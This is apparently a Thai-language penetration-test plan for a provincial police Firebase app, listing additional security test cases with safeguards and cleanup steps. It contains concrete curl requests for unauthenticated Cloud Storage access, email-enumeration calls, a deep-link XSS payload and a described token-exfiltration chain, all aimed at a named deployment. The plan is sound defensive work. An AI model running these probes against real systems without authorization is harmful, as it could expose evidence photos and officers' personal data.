- **Cloud Storage: อ่าน/ลิสต์ไฟล์รูปข้ามสถานีและแบบไม่ล็อกอิน** — ระบุ bucket จาก config (เช่น `police-rtm62-cr.appspot.com` หรือ `.firebasestorage.app`). แบบไม่ล็อกอิน: `curl "https://firebasestorage.googleapis.com/v0/b/<BUCKET>/o?maxResults=1"` (ลิสต์) และดึงวัตถุที่รู้ path: `curl "https://firebasestorage.googleapis.com/v0/b/<BUCKET>/o/<URL-ENCODED-PATH>?alt=media"`. จากนั้นล็อกอินเป็น PATROL สภ.A แล้วลองอ่านรูปที่อ้างถึงใน `photos` ของ สภ.B. ปลอดภัย=403/permission-denied; ช่องโหว่=ได้รายการไฟล์/ไบต์กลับมา. อ่านอย่างเดียว เก็บแค่ HTTP status + ไบต์แรก ปิดบังใบหน้า/ป้ายทะเบียนในหลักฐาน _(เหตุผล: ข้อมูลอ่อนไหวสูงสุด (ภาพที่เกิดเหตุ/ผู้แจ้ง) อยู่ใต้ storage.rules ซึ่งชุด PoC ปัจจุบันไม่แตะและอยู่นอกขอบเขต)_
- **Cloud Storage: อัปโหลดโดยไม่มีสิทธิ์ (บัญชีทดสอบ + cleanup)** — ล็อกอินบัญชีทดสอบสิทธิ์ต่ำ อัปโหลดไฟล์เล็ก benign (PNG 1x1) ไปยัง path ที่ไม่ควรเขียน (โฟลเดอร์ สภ.อื่น/เส้นทาง evidence) ด้วย `POST .../o?name=<path>`. ปลอดภัย=403; ช่องโหว่=200 + สร้างวัตถุสำเร็จ. Cleanup: `DELETE .../o/<path>` ทันทีและบันทึกการลบ ห้าม overwrite ไฟล์เดิมที่มีอยู่ _(เหตุผล: ทดสอบฝั่งเขียนของ storage.rules ซึ่งเปิดช่องยัด/ปลอมหลักฐานภาพได้)_
- **App Check enforcement (ยิงจากนอกแอป)** — จากบริบท Node/curl ล้วน (ไม่มีเบราว์เซอร์/แอป) ยิง F-03 Firestore REST read และ Storage read ด้วย apiKey สาธารณะอย่างเดียว ถ้าได้ข้อมูล = ไม่บังคับ App Check; และส่อง network ของแอปจริงว่ามี header `X-Firebase-AppCheck` หรือไม่ ปลอดภัย=คำขอจาก client ที่ไม่ attested ถูกปฏิเสธ อ่านอย่างเดียว _(เหตุผล: App Check เป็นต้นเหตุที่ทำให้ automate abuse/scrape ได้ และเป็น control คนละตัวกับ firestore.rules ปัจจุบันเป็นแค่ข้อเสนอที่ยังไม่ถูกยืนยัน)_
- **Email/username enumeration ผ่าน Identity Toolkit REST** — เรียก `POST https://identitytoolkit.googleapis.com/v1/accounts:createAuthUri?key=<apiKey>` (หรือ signInWithPassword) ด้วยอีเมลที่รู้ว่ามี vs อีเมลสุ่มที่ไม่มี แล้ว diff คำตอบ (registered flag / EMAIL_NOT_FOUND vs INVALID_PASSWORD) ใช้เฉพาะอีเมลที่รู้อยู่แล้ว/ของตนเอง ไม่รันลิสต์จำนวนมาก ปลอดภัย=คำตอบแยกไม่ออก (เปิด Email Enumeration Protection) _(เหตุผล: ทดสอบ information disclosure ชั้น Auth ที่ไม่เกี่ยวกับ firestore.rules เลย ซึ่งชุด PoC ยังไม่ครอบ)_
- **Login rate-limit/lockout (เฉพาะบัญชีตนเอง, จำกัดจำนวน)** — ยิงรหัสผิด ~15-20 ครั้งกับบัญชีทดสอบของตนเองผ่าน signInWithPassword สังเกต throttle/CAPTCHA/บล็อกชั่วคราว (TOO_MANY_ATTEMPTS_TRY_LATER) ทำจำนวนน้อยและเฉพาะบัญชีตนเองเพื่อไม่ล็อกเจ้าหน้าที่จริง จบแล้วล็อกอินถูกเพื่อยืนยันบัญชียังใช้ได้ ปลอดภัย=มี throttle/CAPTCHA; ช่องโหว่=ยิงได้ไม่จำกัด _(เหตุผล: ประเมิน credential stuffing บนหน้า login — throttle ในตัวของ Firebase อ่อนและอิง IP ยังไม่มี PoC ครอบ)_
- **Token ของบัญชีที่ถูกปิด (active:false) ยังใช้ได้หรือไม่** — ใช้ 2 บัญชีทดสอบ: X ล็อกอินและอ่าน doc ที่อนุญาตได้ก่อน; ใช้บัญชี DUTY_20/ADMIN ทดสอบตั้ง `active:false` ให้ X (แล้วคืนค่าทีหลัง) ภายใน 1 ชม. ใช้ session/token เดิมของ X ยิง read อีกครั้ง ปลอดภัย=ถูกตัดสิทธิ์ทันที (กฎเช็ค active หรือ revoke token); ช่องโหว่=X ยังเข้าถึงได้จน token หมดอายุ Cleanup: คืนค่า active เดิม ใช้เฉพาะบัญชีทดสอบ _(เหตุผล: active เป็น gate ที่พึ่งค่าในเอกสาร — ต้องพิสูจน์ว่า revocation/อายุ token ทำงานจริง ไม่ใช่แค่ซ่อนปุ่มใน UI)_
- **mustChangePassword bypass (ยิง Firestore ตรง)** — บนบัญชีทดสอบที่ตั้ง `mustChangePassword:true` แทนที่จะใช้ UI ให้ยิง Firestore ตรง (REST/console SDK) อ่าน doc ที่บทบาทนั้นอ่านได้ ปลอดภัย=ยังถูกจำกัด/ไม่ได้สิทธิ์เพิ่ม; ช่องโหว่=เข้าถึง Firestore ได้เต็มแม้มี flag อ่านอย่างเดียว _(เหตุผล: ยืนยันว่า flag เป็น UI-only ไม่ใช่กำแพงสิทธิ์ ซึ่งยังไม่มีใน PoC set)_
- **XSS → token exfiltration chain (contained, ไม่ส่งออก)** — ในเซสชันเบราว์เซอร์ของตนเอง เปิด DevTools → Application → IndexedDB → `firebaseLocalStorageDb` แสดงว่ามี token string อยู่ (อย่าส่งออกไปที่ใด) เพื่อชี้ว่า payload F-08 รันโค้ดเดียวกันแล้ว POST token ออกได้ ปิดบัง token ในภาพหลักฐาน ปลอดภัย=มี CSP กันสคริปต์ที่ฝัง/token เข้าถึงจาก JS ไม่ได้ _(เหตุผล: ยกระดับ F-08 จาก 'alert เด้ง' เป็น 'ยึดบัญชีถาวร' และผลักดันความจำเป็นของ CSP ซึ่ง F-08 ยังไม่ต่อยอด)_
- **Reflected/DOM XSS ผ่านพารามิเตอร์ deep link** — เปิดแอปด้วยพารามิเตอร์ประดิษฐ์ เช่น `?o=%22%3E%3Cimg%20src=x%20onerror=console.log(document.domain)%3E` สังเกตว่าค่าถูกใส่ลง innerHTML แบบไม่ escape หรือไม่ ใช้ marker ที่ไม่เรียกออกนอก (console.log) และทำในเบราว์เซอร์ตนเองเท่านั้น ปลอดภัย=ค่า escaped/ถูกละเลย; ช่องโหว่=marker ทำงาน _(เหตุผล: ลิงก์ `?o=`/`?k=` ถูกแปะในกลุ่ม LINE — reflected param XSS ไม่ต้องมีข้อมูล stored ก็ยิงใส่ผู้รับลิงก์ได้ เป็นเวกเตอร์ที่ F-07/F-08 ไม่ครอบ)_
- **Security headers / clickjacking baseline** — `curl -I https://police-rtm62-cr.web.app/` (หรือดู DevTools → Network → Headers) ตรวจ Content-Security-Policy, X-Frame-Options/frame-ancestors, Referrer-Policy, HSTS แล้วลองโหลดแอปใน `<iframe>` บนหน้า localhost ที่โฮสต์เอง ปลอดภัย=กัน framing + มี CSP; ช่องโหว่=frame ได้ + ไม่มี CSP อ่านอย่างเดียว _(เหตุผล: ไม่มี finding เรื่อง header; clickjacking บนปุ่มสั่งการเป็นความเสี่ยงจริง และ CSP เป็นด่านสองของ F-08)_
- **list vs get รายทุก collection (pageSize=1)** — ล็อกอินบัญชีสิทธิ์ต่ำ สำหรับแต่ละ collection (users, roster, forcePlan, forceMonths, teamRoster, inviteCodes, audit, photos, config) ลอง `list`/query จำกัด pageSize=1 และลอง `get` เอกสารของ สภ.อื่นที่รู้ id บันทึกว่าอันไหนผ่าน/ถูกปฏิเสธ ปลอดภัย=ถูกปฏิเสธทุกที่ที่ NFR-21 ใช้ อ่านอย่างเดียว pageSize=1 เพื่อลดข้อมูลที่ดึง _(เหตุผล: Firestore แยกสิทธิ์ get กับ list; ปิดช่องว่าง collection coverage (เพิ่ม teamRoster/inviteCodes/photos/config ที่กฎที่เสนอตั้งเป็น signedIn() เฉย ๆ))_
- **Cross-station/privilege WRITE ไป collection อื่น (canary + cleanup)** — บัญชีสิทธิ์ต่ำ ลองเขียนน้อยที่สุดไปยัง doc ที่ไม่ควรควบคุม — เลี่ยงแก้ของจริงโดยสร้าง doc ทดสอบติดป้ายชัด เช่น `__pentest_tmp` ใน roster/forcePlan/teamRoster/config/forceMonths ปลอดภัย=permission-denied; ช่องโหว่=เขียนสำเร็จ Cleanup: ลบ doc ทดสอบ/ถอนฟิลด์ที่เพิ่มทันที ห้ามแตะแถวปฏิบัติงานจริง _(เหตุผล: F-02/F-05 ยิงแค่ users/inviteCodes — กฎ write ของ roster/forcePlan/forceMonths/teamRoster/config ยังไม่ถูกทดสอบเลย)_
- **Orders/incidents: ยืนยันชื่อ collection แล้วทดสอบ read ข้ามสถานี (F-07 ของจริง)** — ใน DevTools ของบัญชีสิทธิ์ต่ำ สังเกต network ตอนเปิดเคส/คำสั่งปกติเพื่อจับ 'ชื่อ collection/เส้นทาง' จริงของ orders/incident แล้วลอง `get` เอกสาร id ของ สภ.อื่น (เช่นจากลิงก์ `?o=INC-...`) และลอง `list` แบบจำกัด ปลอดภัย=permission-denied/ว่างเปล่า; ช่องโหว่=เห็นข้อมูลเคส อ่านอย่างเดียว _(เหตุผล: F-07 ชี้ที่ orders/incident แต่ firestore.rules ที่เสนอไม่มีกฎ collection นี้เลย ต้องรู้ชื่อจริงก่อนจึงเขียนกฎและทดสอบได้)_
- **DEPUTY_CMDR ดึง PII เต็มได้หรือไม่ (NFR-21 callsign-only)** — ล็อกอินบัญชีทดสอบ DEPUTY_CMDR แล้วอ่าน users/roster ของ สภ.อื่น ตรวจว่า payload มีฟิลด์ PII เต็ม (ชื่อ-สกุล, เบอร์, อีเมล) หรือเฉพาะ callsign/นามเรียกขาน ปลอดภัย=ได้เฉพาะนามเรียกขาน; ช่องโหว่=ได้ PII เต็มทั้งจังหวัด อ่านอย่างเดียว ปิดบังในหลักฐาน _(เหตุผล: NFR-21 กำหนด DEPUTY เห็นทั้งจังหวัดแต่ไม่เห็น PII เต็ม — document-level rules redact รายฟิลด์ไม่ได้ กฎที่เสนอให้ isProvinceWide() อ่านเต็ม จึงต้องมี PoC ยืนยันการละเมิดนี้)_
- **Google personal-account sign-in / ขอบเขตโดเมน Auth (+cleanup)** — ลองล็อกอินด้วยบัญชี Google ส่วนตัวของผู้ทดสอบเอง (ไม่ใช่บัญชีตำรวจ) ดูว่าได้ ID token และสร้าง users/{uid} ของตนเองได้หรือไม่ และบัญชีที่ยัง active:false นั้นอ่าน photos/inviteCodes/config (tier `signedIn()`) ได้ก่อนถูกอนุมัติหรือไม่ ปลอดภัย=ถูกจำกัดโดเมน/ปฏิเสธการล็อกอิน Cleanup: ลบ users doc ทดสอบ/ปิดบัญชีทดสอบ _(เหตุผล: ถ้า Google Sign-In ไม่จำกัดโดเมน `signedIn()` ไม่ใช่กำแพง — คนทั่วไปเข้าถึง tier นี้ได้ ทำให้กฎ photos/inviteCodes/config ที่ตั้ง signedIn() รั่วต่อสาธารณะโดยปริยาย)_
- **Firebase Emulator: rules unit test ก่อน/หลังแก้** — ใช้ `@firebase/rules-unit-testing` + `firebase emulators:start --only firestore` เขียนเทสยืนยันเคส F-01..F-05 รวมถึง photos ข้ามสถานี, orders/incidents, และ DEPUTY PII ว่า allow/deny ตรงตามคาด รันทั้งกับกฎหลวม (จำลองสภาพปัจจุบัน) และกฎใหม่ที่เสนอ _(เหตุผล: วิธี non-destructive ที่ reproducible ที่สุดในการพิสูจน์ว่าตัวแก้ปิดช่องได้จริงโดยไม่ต้องยิง production และใช้เป็น regression guard สำหรับขั้น re-verify (หัวข้อ 7))_
